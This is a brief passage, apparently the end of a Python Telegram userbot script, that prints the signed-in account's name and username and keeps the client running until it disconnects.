    print(f"Userbot running as {me.first_name} (@{me.username}).")
    await client.run_until_disconnected()


if __name__ == "__main__":
    client.loop.run_until_complete(main())